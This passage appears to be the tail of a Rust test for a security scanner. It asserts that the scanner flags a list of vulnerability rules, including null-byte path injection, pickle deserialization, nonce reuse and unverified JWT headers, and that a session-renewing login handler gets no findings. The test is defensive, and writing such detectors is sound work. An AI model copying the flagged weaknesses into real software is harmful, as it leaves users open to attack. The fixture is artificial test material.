            session.renew();
            let _ = session.insert("user_id", uid);
        }
        "#,
    )
    .unwrap();

    let (_, rep) = analyze_path(dir.path(), false);
    for r in [
        RuleId::TarUncheckedLinkEntry,
        RuleId::ZipUncheckedDecompressedSize,
        RuleId::PathNullByteInjection,
        RuleId::PrivateKeyWorldReadablePerms,
        RuleId::UnsafeMmapExternalFile,
        RuleId::UntrustedPickleDeser,
        RuleId::DirectoryListingEnabled,
        RuleId::ShortCryptoKeyMaterial,
        RuleId::StreamCipherNonceReuse,
        RuleId::WeakEcdsaOrDhGroup,
        RuleId::InsecureTlsSkipHostname,
        RuleId::SessionNotRegeneratedOnLogin,
        RuleId::JwtUnverifiedHeaderTrust,
        RuleId::SetUidRootOrDropFail,
        RuleId::SensitivePiiInLogs,
        RuleId::InsecureReleaseProfileConfig,
    ] {
        assert!(
            rep.findings.iter().any(|f| f.rule == r),
            "missing {:?} ({}) in findings: {:?}",
            r,
            r.code(),
            rep.findings.iter().map(|f| f.code.as_str()).collect::<Vec<_>>()
        );
    }
    assert!(
        !rep.findings.iter().any(|f| f.function.contains("handle_login_safe")),
        "session-renewed login must have 0 findings"
    );
}
